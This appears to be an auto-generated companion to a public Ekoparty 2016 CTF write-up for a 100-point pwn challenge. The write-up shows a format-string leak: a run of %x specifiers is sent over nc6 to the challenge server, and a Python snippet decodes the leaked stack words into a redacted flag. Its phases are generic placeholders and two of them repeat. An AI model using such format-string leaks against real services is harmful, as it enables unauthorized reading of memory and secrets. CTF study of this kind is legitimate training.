# My first service I (pwn 100)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-56C637243ADF2EFC`
> Repository: p4-team/ctf
> Original path: 2016-10-26-ekoparty/pwn_100/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-10-26-ekoparty/pwn_100/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2016 10 26 Ekoparty
**Difficulty:** 

## Description

Public 2016 10 26 ekoparty write-up for My first service I (pwn 100).

## Concept

Public 2016 10 26 ekoparty write-up for My first service I (pwn 100).

## Objective

Reproduce the documented solution for My first service I (pwn 100) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** Welcome to my first service
Please input the secret key:

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
nc6 9a958a70ea8697789e52027dc12d7fe98cad7833.ctf.site 35000
nc6: using stream socket
Welcome to my first service
Please input the secret key: %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x
Invalid key: 0 1 0 0 0 a 0 454b4f7b 4c614269 67426566 3072647d 0 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
x = '454b4f7b4c614269674265663072647d02578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578202578'

print("".join([chr(int(c,16)) for c in [x[i]+x[i+1] for i in range(0,len(x)-1,2)]]))
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
'<REDACTED_FLAG>\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W\x82\x02W'

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** Welcome to my first service
Please input the secret key:

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
nc6 9a958a70ea8697789e52027dc12d7fe98cad7833.ctf.site 35000
nc6: using stream socket
Welcome to my first service
Please input the secret key: %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x
Invalid key: 0 1 0 0 0 a 0 454b4f7b 4c614269 67426566 3072647d 0 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578 20257820 25782025 78202578

## Source

- Repository: `p4-team/ctf`
- Path: `2016-10-26-ekoparty/pwn_100/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-10-26-ekoparty/pwn_100/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
